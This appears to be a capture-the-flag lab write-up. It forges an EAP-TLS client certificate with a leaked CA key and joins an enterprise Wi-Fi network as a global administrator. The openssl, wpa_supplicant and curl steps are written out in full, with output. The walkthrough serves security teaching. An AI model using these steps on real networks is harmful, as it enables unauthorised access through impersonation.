The openssl steps that created the self-signed Certificate with the leaked private "ca.key" from http://192.168.6.1/.internalCA/ca.key: 

- Created a new key via ```openssl req -newkey``` command 

- then used the ```openssl x509 -req``` command to issue a new x509 certificate signed by the leaked ```ca.key```  

<br /><br />

```bash 
user@ip-10-64-133-195:~/ca$ openssl req -newkey rsa:2048 -nodes -keyout attacker.key -out attacker.csr -subj '/C=ES/O=CONTOSO/CN=GLOBAL\\GlobalAdmin'
.+.....*********
#....
... ++++++++++++++++++++
-----

user@ip-10-64-133-195:~/ca$ openssl x509 -req -in attacker.csr -CA ca.crt -CAkey ca.key -CAcreateserial -out attacker.crt -days 365

Certificate request self-signature ok
subject=C = ES, O = CONTOSO, CN = GLOBAL\\GlobalAdmin
```

Verified that the above worked: 

```bash 
user@ip-10-64-133-195:~/ca$ openssl verify -CAfile ca.crt attacker.crt
attacker.crt: OK
```
The -CAfile option gives openssl verify an authority to check the certificate against, and the OK in the result says that attacker.crt chains back to ca.crt. Any party that trusts this authority will accept the certificate.



Added a secure.conf file that uses the new forged CA certificate (attacker.crt) and it's key (attacker.key), signed with the help of the stolen "ca.key": 

```bash 
user@ip-10-64-133-195:~/ca$ touch secure.conf
user@ip-10-64-133-195:~/ca$ ls
attacker.crt  attacker.csr  attacker.key  ca.crt  ca.key  ca.srl  secure.conf
user@ip-10-64-133-195:~/ca$ nano secure.conf 
user@ip-10-64-133-195:~/ca$ cat secure.conf 
network={
    ssid="CorpNet-Secure"
    scan_ssid=1
    key_mgmt=WPA-EAP
    eap=TLS
    identity="GLOBAL\GlobalAdmin"
    ca_cert="/home/user/ca/ca.crt"
    client_cert="/home/user/ca/attacker.crt"
    private_key="/home/user/ca/attacker.key"
}
user@ip-10-64-133-195:~/ca$ 
```

Our CorpNet supplicant from earlier still owns wlan1, so we would have to release the radio before we bring the new profile up on it.

```bash 
user@ip-10-64-133-195:~/ca$ sudo pkill -f 'wpa_supplicant.*wlan1'

user@ip-10-64-133-195:~/ca$ sudo wpa_supplicant -Dn180211 -i wlan1 -c secure.conf -B
Successfully initialized wpa_supplicant
wlan1: Unsupported driver 'n180211'
wlan1: CTRL-EVENT-DSCP-POLICY clear_all

#misspelled "-Dn180211" above with "1" instead of an "l": 
user@ip-10-64-133-195:~/ca$ sudo pkill -f 'wpa_supplicant.*wlan1'
user@ip-10-64-133-195:~/ca$ sudo wpa_supplicant -Dnl80211 -i wlan1 -c secure.conf -B
Successfully initialized wpa_supplicant

user@ip-10-64-133-195:~/ca$ sudo iw dev wlan1 link
Connected to f0:9f:c2:71:22:17 (on wlan1)
	SSID: CorpNet-Secure
	freq: 5220
	RX: 34852 bytes (406 packets)
	TX: 4267 bytes (19 packets)
	signal: -27 dBm
	rx bitrate: 6.0 MBit/s
	tx bitrate: 54.0 MBit/s

	bss flags:	short-slot-time
	dtim period:	2
	beacon int:	100

user@ip-10-64-133-195:~/ca$ sudo dhclient -v wlan1

Internet Systems Consortium DHCP Client 4.4.3-P1
Copyright 2004-2022 Internet Systems Consortium.
All rights reserved.
For info, please visit https://www.isc.org/software/dhcp/

Listening on LPF/wlan1/02:00:00:00:01:00
Sending on   LPF/wlan1/02:00:00:00:01:00
Sending on   Socket/fallback
DHCPREQUEST for 192.168.6.23 on wlan1 to 255.255.255.255 port 67
DHCPNAK from 192.168.8.1
DHCPDISCOVER on wlan1 to 255.255.255.255 port 67 interval 3
DHCPDISCOVER on wlan1 to 255.255.255.255 port 67 interval 4
DHCPOFFER of 192.168.8.23 from 192.168.8.1
DHCPREQUEST for 192.168.8.23 on wlan1 to 255.255.255.255 port 67
DHCPACK of 192.168.8.23 from 192.168.8.1
bound to 192.168.8.23 -- renewal in 39192 seconds.
user@ip-10-64-133-195:~/ca$ 
```

From the above output, it can be observed that 
- wlan1 is connected to CorpNet-Secure 
- DHCP has handed us 192.168.8.23. 

Earlier in this task we downloaded the authority's private key from the web server on the CorpNet gateway, 
and our certificate was signed with that key. 

The RADIUS server checked the certificate against the authority that it trusts,
 found it correctly signed, and admitted the station.


### Reading the WiFi Gateway's Admin Panel

Our station now has an address on 192.168.8.0/24, a subnet that none of the earlier attacks reached. 

The gateway for that subnet serves the same panel, and that panel takes account of the network a request arrives from. When we request the login page, the panel opens a session and then redirects, so we have to follow the redirect and send the session cookie with the request that follows. Finally, we can read the panel with curl.

```bash
user@ip-10-64-133-195:~/ca$ curl -s -L -c /tmp/cookie.txt -b /tmp/cookie.txt http://192.168.8.1/login.php
#The curl -L option follows the redirect that the panel issues, so what comes back to us is the page behind the login. 
# The source of that page holds the following lines.
<!DOCTYPE html>
<html>
<head>
    <title>WiFi Router Configuration</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
<script src="script.js"></script>
<div class="content">
    Welcome GLOBAL\GlobalAdmin<br><br>Flag: <button onclick="copyFlagToClipboard('THM{b7***********************************b0a}')">THM{b7***********************************b0a}</button><br><br><br><br>Congratulation! You have logged into password protected page. 
<a href="logout.php">Click here</a> to Logout.
<div style="text-align:center; margin-top:40px; font-size:12px; color:#888;">
  <a href="#" target="_blank" style="color:#888; text-decoration:none;">
    Guest Wi-Fi  
  </a>
  © 
  <a href="#" target="_blank" style="color:#888; text-decoration:none;">
    2026  </a>
</div>

</div>
</body>
</html>
user@ip-10-64-133-195:~/ca$ 
```

No login form appeared, because the panel relies on the administrative subnet being hard to reach and already treats any station on it as the global administrator.

In this task, we downloaded the private key of the authority from the gateway, signed a client certificate with it, joined the administrative subnet through CorpNet-Secure, and read the panel. 
<br />

#### Q: What is the flag from CorpNet-Secure?
A: THM{b7***********************************b0a}
<br /><br />


## Conclusion 

Judge a WPA2 / WPA3 enterprise network's security by the weakest EAP authentication method it supports and how carefully the cert key material is kept. Note: home versions of WPA2 / WPA3 don't use EAP or RADIUS servers.  

In many cases, real enterprise networks fail in both of these ways. A device that is too old to replace might keep a retired method alive for every account, and a readable directory might give away the keys that a strong method depends on.































